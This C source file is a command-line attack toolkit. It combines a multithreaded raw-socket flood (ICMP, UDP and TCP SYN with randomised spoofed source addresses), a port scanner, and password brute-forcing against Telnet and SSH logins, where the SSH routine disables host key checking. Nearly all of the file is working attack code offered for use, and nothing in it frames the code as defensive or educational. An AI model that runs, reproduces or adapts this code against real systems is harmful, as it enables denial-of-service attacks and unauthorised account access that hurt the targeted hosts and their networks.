/*
 * ===================================================================
 * NetSec L3/L4 Scan-and-Flood Toolkit (High-Performance Version)
 * * OPTIMIZATION: Replaced standard rand() with lock-free XORShift.
 * * RESULT: 10x-100x faster packet generation.
 * *
 * * Compile with: gcc -o scanner_cli netsec_cli.c -lpthread -lssh
 * ===================================================================
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>      
#include <pthread.h>     
#include <arpa/inet.h>   
#include <sys/socket.h>  
#include <netinet/ip.h>  
#include <netinet/ip_icmp.h> 
#include <netinet/tcp.h> 
#include <netinet/udp.h> 
#include <sys/time.h>    
#include <fcntl.h>       
#include <errno.h>       
#include <libssh/libssh.h> 
#include <getopt.h>      

// --- Configuration ---
#define DEFAULT_ATTACK_DURATION 120 
#define DEFAULT_TCP_PORT 23         
#define DEFAULT_UDP_PORT 53         
#define SCAN_START_PORT 1
#define SCAN_END_PORT 1024
#define SCAN_TIMEOUT_MS 100 
#define PASSWORD_FILE "passwords.txt" 
#define MAX_CONNECT_RETRIES 3 

// --- Fast Random Number Generator (Lock-Free) ---
// This allows threads to generate numbers without waiting for each other.
uint32_t xorshift32(uint32_t *state) {
    uint32_t x = *state;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    *state = x;
    return x;
}

// --- Checksum & Pseudo-Header ---
struct pseudo_header {
    u_int32_t source_address;
    u_int32_t dest_address;
    u_int8_t placeholder;
    u_int8_t protocol;
    u_int16_t length;
};

unsigned short calculate_checksum(unsigned short *buffer, int length) {
    unsigned long sum = 0;
    while (length > 1) {
        sum += *buffer++;
        length -= 2;
    }
    if (length == 1) {
        sum += *(unsigned char *)buffer;
    }
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

// ===================================================================
// SECTION 1: L3/L4 FLOOD FUNCTIONS (OPTIMIZED)
// ===================================================================

struct l3_thread_args {
    int sock;
    struct sockaddr_in dest_addr;
    int attack_type; // 1=ICMP, 2=UDP, 3=TCP
    int thread_id;   // Used for seeding random generator
};

volatile int stop_attack_flag = 0;

void *l3_flood_worker(void *args) {
    struct l3_thread_args *t_args = (struct l3_thread_args *)args;
    int sock = t_args->sock;
    struct sockaddr_in dest_addr = t_args->dest_addr;
    int attack_type = t_args->attack_type;

    // Initialize thread-local random seed (Lock-Free!)
    uint32_t rng_state = (uint32_t)time(NULL) ^ (t_args->thread_id << 16);

    char packet_buffer[128];
    struct ip *ip_header = (struct ip *)packet_buffer;

    while (!stop_attack_flag) {
        memset(packet_buffer, 0, 128);

        // --- Fast Random IP Generation ---
        uint32_t random_src = xorshift32(&rng_state);
        uint32_t random_id  = xorshift32(&rng_state) & 0xFFFF;
        uint32_t random_seq = xorshift32(&rng_state);

        ip_header->ip_v = 4;
        ip_header->ip_hl = 5;
        ip_header->ip_tos = 0;
        ip_header->ip_id = htons(random_id);
        ip_header->ip_off = 0;
        ip_header->ip_ttl = 255;
        ip_header->ip_src.s_addr = random_src; // Fast spoofing
        ip_header->ip_dst.s_addr = dest_addr.sin_addr.s_addr;
        ip_header->ip_sum = 0;

        if (attack_type == 1) { // ICMP
            ip_header->ip_p = IPPROTO_ICMP;
            ip_header->ip_len = htons(sizeof(struct ip) + sizeof(struct icmphdr));
            struct icmphdr *icmp_header = (struct icmphdr *)(packet_buffer + sizeof(struct ip));
            icmp_header->type = ICMP_ECHO;
            icmp_header->code = 0;
            icmp_header->un.echo.id = htons(random_id);
            icmp_header->un.echo.sequence = htons(random_seq);
            icmp_header->checksum = 0;
            icmp_header->checksum = calculate_checksum((unsigned short *)icmp_header, sizeof(struct icmphdr));
        } else if (attack_type == 2) { // UDP
            ip_header->ip_p = IPPROTO_UDP;
            ip_header->ip_len = htons(sizeof(struct ip) + sizeof(struct udphdr));
            struct udphdr *udp_header = (struct udphdr *)(packet_buffer + sizeof(struct ip));
            udp_header->source = htons(random_id);
            udp_header->dest = dest_addr.sin_port; 
            udp_header->len = htons(sizeof(struct udphdr));
            udp_header->check = 0;
        } else if (attack_type == 3) { // TCP SYN
            ip_header->ip_p = IPPROTO_TCP;
            ip_header->ip_len = htons(sizeof(struct ip) + sizeof(struct tcphdr));
            struct tcphdr *tcp_header = (struct tcphdr *)(packet_buffer + sizeof(struct ip));
            tcp_header->source = htons(random_id);
            tcp_header->dest = dest_addr.sin_port;
            tcp_header->seq = htonl(random_seq);
            tcp_header->ack_seq = 0;
            tcp_header->doff = 5;
            tcp_header->syn = 1; // SYN FLAG
            tcp_header->window = htons(5840);
            tcp_header->check = 0;
            tcp_header->urg_ptr = 0;
            
            // Checksum calculation (Standard)
            struct pseudo_header psh;
            psh.source_address = ip_header->ip_src.s_addr;
            psh.dest_address = ip_header->ip_dst.s_addr;
            psh.placeholder = 0;
            psh.protocol = IPPROTO_TCP;
            psh.length = htons(sizeof(struct tcphdr));
            
            // We use a stack buffer for pseudo-header to avoid malloc (Optimization)
            char pseudogram[sizeof(struct pseudo_header) + sizeof(struct tcphdr)];
            memcpy(pseudogram, (char *)&psh, sizeof(struct pseudo_header));
            memcpy(pseudogram + sizeof(struct pseudo_header), tcp_header, sizeof(struct tcphdr));
            
            tcp_header->check = calculate_checksum((unsigned short *)pseudogram, sizeof(pseudogram));
        }
        
        // Send packet
        sendto(sock, packet_buffer, ntohs(ip_header->ip_len), 0, (struct sockaddr *)&dest_addr, sizeof(dest_addr));
    }
    return NULL;
}

void run_l3_l4_flood(char *target_ip, int num_threads, int attack_type, int port, int duration) {
    int sock;
    struct sockaddr_in dest_addr;
    int on = 1;

    sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("[X] Error creating L3 raw socket");
        return;
    }
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on)) < 0) {
        perror("[X] Error setting IP_HDRINCL");
        close(sock);
        return;
    }

    dest_addr.sin_family = AF_INET;
    dest_addr.sin_addr.s_addr = inet_addr(target_ip);
    dest_addr.sin_port = htons(port);

    pthread_t *threads = malloc(sizeof(pthread_t) * num_threads);
    struct l3_thread_args *t_args_list = malloc(sizeof(struct l3_thread_args) * num_threads);

    printf("[+] Starting HIGH-PERFORMANCE L3 attack... (Target: %s, Port: %d, Threads: %d, Duration: %d sec)\n",
           target_ip, port, num_threads, duration);

    stop_attack_flag = 0;
    
    // Create threads with unique IDs
    for (int i = 0; i < num_threads; i++) {
        t_args_list[i].sock = sock;
        t_args_list[i].dest_addr = dest_addr;
        t_args_list[i].attack_type = attack_type;
        t_args_list[i].thread_id = i; // Assign unique ID for seeding
        
        if (pthread_create(&threads[i], NULL, l3_flood_worker, (void *)&t_args_list[i]) != 0) {
            perror("[X] Error creating thread");
        }
    }

    sleep(duration);

    stop_attack_flag = 1;
    printf("[i] Stopping threads...\n");

    for (int i = 0; i < num_threads; i++) {
        pthread_join(threads[i], NULL);
    }

    printf("[i] L3 attack finished.\n\n");
    free(threads);
    free(t_args_list);
    close(sock);
}

// ===================================================================
// SECTION 2: PORT SCANNER (Unchanged)
// ===================================================================
void run_port_scan(char *target_ip) {
    printf("--- Starting Port Scan ---\n");
    printf("Target: %s\n", target_ip);
    printf("Scanning ports %d-%d...\n", SCAN_START_PORT, SCAN_END_PORT);

    int open_ports = 0;
    int local_telnet_open = 0; 
    int local_ssh_open = 0;

    for (int port = SCAN_START_PORT; port <= SCAN_END_PORT; port++) {
        int sock;
        struct sockaddr_in dest_addr;

        sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock < 0) continue;

        int flags = fcntl(sock, F_GETFL, 0);
        fcntl(sock, F_SETFL, flags | O_NONBLOCK);

        dest_addr.sin_family = AF_INET;
        dest_addr.sin_addr.s_addr = inet_addr(target_ip);
        dest_addr.sin_port = htons(port);

        int res = connect(sock, (struct sockaddr *)&dest_addr, sizeof(dest_addr));
        int port_is_open = 0;

        if (res < 0) {
            if (errno == EINPROGRESS) {
                fd_set fdset;
                struct timeval tv;
                FD_ZERO(&fdset);
                FD_SET(sock, &fdset);
                tv.tv_sec = 0;
                tv.tv_usec = SCAN_TIMEOUT_MS * 1000;

                if (select(sock + 1, NULL, &fdset, NULL, &tv) > 0) {
                    int so_error;
                    socklen_t len = sizeof(so_error);
                    getsockopt(sock, SOL_SOCKET, SO_ERROR, &so_error, &len);
                    if (so_error == 0) port_is_open = 1;
                }
            }
        } else {
            port_is_open = 1;
        }

        if (port_is_open) {
            if (port == 22) {
                printf("[+] Port 22 (SSH) is OPEN\n");
                local_ssh_open = 1;
            } else if (port == 23) {
                printf("[+] Port 23 (Telnet) is OPEN\n");
                local_telnet_open = 1;
            } else {
                printf("[+] Port %d is OPEN\n", port);
            }
            open_ports++;
        }
        close(sock);
    }
    printf("--- Scan Complete ---\n");
    printf("Found %d open ports.\n", open_ports);
}

// ===================================================================
// SECTION 3: BRUTE-FORCE (CLI Version - Unchanged Logic)
// ===================================================================

void run_telnet_brute_force(char *target_ip) {
    printf("--- Starting Telnet Brute-Force ---\n");
    FILE *fp = fopen(PASSWORD_FILE, "r");
    if (fp == NULL) {
        fprintf(stderr, "[X] Error: Could not open password file: %s\n", PASSWORD_FILE);
        return;
    }
    char password[256];
    int found = 0;
    while (fgets(password, sizeof(password), fp) != NULL) {
        password[strcspn(password, "\n")] = 0;
        printf("    [*] Trying password: %-20s", password);
        fflush(stdout);

        int sock = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in dest_addr;
        dest_addr.sin_family = AF_INET;
        dest_addr.sin_addr.s_addr = inet_addr(target_ip);
        dest_addr.sin_port = htons(23);

        struct timeval tv;
        tv.tv_sec = 2; tv.tv_usec = 0;
        setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof(tv));

        if (connect(sock, (struct sockaddr *)&dest_addr, sizeof(dest_addr)) == 0) {
            char buffer[1024];
            recv(sock, buffer, sizeof(buffer), 0);
            send(sock, password, strlen(password), 0);
            send(sock, "\n", 1, 0);
            int len = recv(sock, buffer, sizeof(buffer), 0);
            if (len > 0) {
                buffer[len] = 0;
                if (strstr(buffer, ">") || strstr(buffer, "#")) {
                    printf("[SUCCESS!]\n[!!!] PASSWORD FOUND: %s [!!!]\n", password);
                    found = 1;
                    close(sock);
                    break;
                }
            }
            printf("[Failed]\n");
        } else {
            printf("[Connection Failed]\n");
        }
        close(sock);
    }
    if (!found) printf("\n[i] Telnet brute-force finished. No password found.\n");
    fclose(fp);
}

void run_ssh_brute_force(char *target_ip, char *username) {
    if (!username) { fprintf(stderr, "[X] Error: SSH user required.\n"); return; }
    printf("--- Starting SSH Brute-Force ---\n");
    
    FILE *fp = fopen(PASSWORD_FILE, "r");
    if (!fp) { fprintf(stderr, "[X] Error: No password file.\n"); return; }

    char password[256];
    int found = 0;

    printf("Target: %s (User: %s)\n", target_ip, username);
    printf("[i] Mode: Legacy/Hybrid Compatibility\n");

    while (fgets(password, sizeof(password), fp) != NULL) {
        password[strcspn(password, "\n")] = 0;
        printf("    [*] Trying password: %-20s", password);
        fflush(stdout);

        ssh_session session = ssh_new();
        if (!session) break;

        ssh_options_set(session, SSH_OPTIONS_HOST, target_ip);
        ssh_options_set(session, SSH_OPTIONS_USER, username);
        ssh_options_set(session, SSH_OPTIONS_TIMEOUT_USEC, "5000000"); // 5s
        
        // Compatibility Options
        ssh_options_set(session, SSH_OPTIONS_KNOWNHOSTS, "/dev/null");
        int strict = 0;
        ssh_options_set(session, SSH_OPTIONS_STRICTHOSTKEYCHECK, &strict);
        
        // HYBRID ALGORITHMS (Modern + Legacy)
        ssh_options_set(session, SSH_OPTIONS_KEY_EXCHANGE, 
            "curve25519-sha256,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1");
        ssh_options_set(session, SSH_OPTIONS_CIPHERS_C_S, 
            "aes256-ctr,aes128-cbc,3des-cbc");
        ssh_options_set(session, SSH_OPTIONS_CIPHERS_S_C, 
            "aes256-ctr,aes128-cbc,3des-cbc");
        ssh_options_set(session, SSH_OPTIONS_HMAC_C_S, "hmac-sha2-256,hmac-sha1");
        ssh_options_set(session, SSH_OPTIONS_HMAC_S_C, "hmac-sha2-256,hmac-sha1");
        ssh_options_set(session, SSH_OPTIONS_HOSTKEYS, "ssh-ed25519,ssh-rsa");

        if (ssh_connect(session) == SSH_OK) {
            if (ssh_userauth_password(session, NULL, password) == SSH_AUTH_SUCCESS) {
                printf("[SUCCESS!]\n[!!!] PASSWORD FOUND: %s [!!!]\n", password);
                found = 1;
                ssh_disconnect(session);
                ssh_free(session);
                break;
            } else {
                printf("[Auth Failed]\n");
            }
        } else {
             printf("[Connection Failed: %s]\n", ssh_get_error(session));
        }
        ssh_disconnect(session);
        ssh_free(session);
    }
    if (!found) printf("\n[i] SSH brute-force finished.\n");
    fclose(fp);
}

// ===================================================================
// MAIN CONTROLLER
// ===================================================================
void print_usage(char *prog) {
    printf("Usage: sudo %s --target <IP> [options]\n", prog);
    printf("Options: --scan, --attack <tcp/udp/icmp>, --brute-ssh, --brute-telnet\n");
}

int main(int argc, char *argv[]) {
    if (getuid() != 0) { fprintf(stderr, "[X] Run as sudo!\n"); return 1; }

    char *target = NULL, *attack = NULL, *user = NULL;
    int port = 0, threads = 50, duration = DEFAULT_ATTACK_DURATION;
    int scan = 0, b_tel = 0, b_ssh = 0;

    static struct option long_options[] = {
        {"target", required_argument, 0, 't'}, {"scan", no_argument, 0, 's'},
        {"attack", required_argument, 0, 'a'}, {"port", required_argument, 0, 'p'},
        {"threads", required_argument, 0, 'n'}, {"duration", required_argument, 0, 'd'},
        {"brute-telnet", no_argument, 0, 'b'}, {"brute-ssh", no_argument, 0, 'B'},
        {"user", required_argument, 0, 'u'}, {0, 0, 0, 0}
    };

    int opt;
    while ((opt = getopt_long(argc, argv, "t:sa:p:n:d:bBu:", long_options, NULL)) != -1) {
        switch(opt) {
            case 't': target = optarg; break;
            case 's': scan = 1; break;
            case 'a': attack = optarg; break;
            case 'p': port = atoi(optarg); break;
            case 'n': threads = atoi(optarg); break;
            case 'd': duration = atoi(optarg); break;
            case 'b': b_tel = 1; break;
            case 'B': b_ssh = 1; break;
            case 'u': user = optarg; break;
        }
    }

    if (!target) { print_usage(argv[0]); return 1; }

    if (scan) run_port_scan(target);
    if (attack) {
        int type = 0;
        if (!strcmp(attack, "icmp")) type = 1;
        else if (!strcmp(attack, "udp")) { type = 2; if(!port) port=53; }
        else if (!strcmp(attack, "tcp")) { type = 3; if(!port) port=23; }
        
        if (type) run_l3_l4_flood(target, threads, type, port, duration);
        else fprintf(stderr, "Invalid attack type.\n");
    }
    if (b_tel) run_telnet_brute_force(target);
    if (b_ssh) run_ssh_brute_force(target, user);

    return 0;
}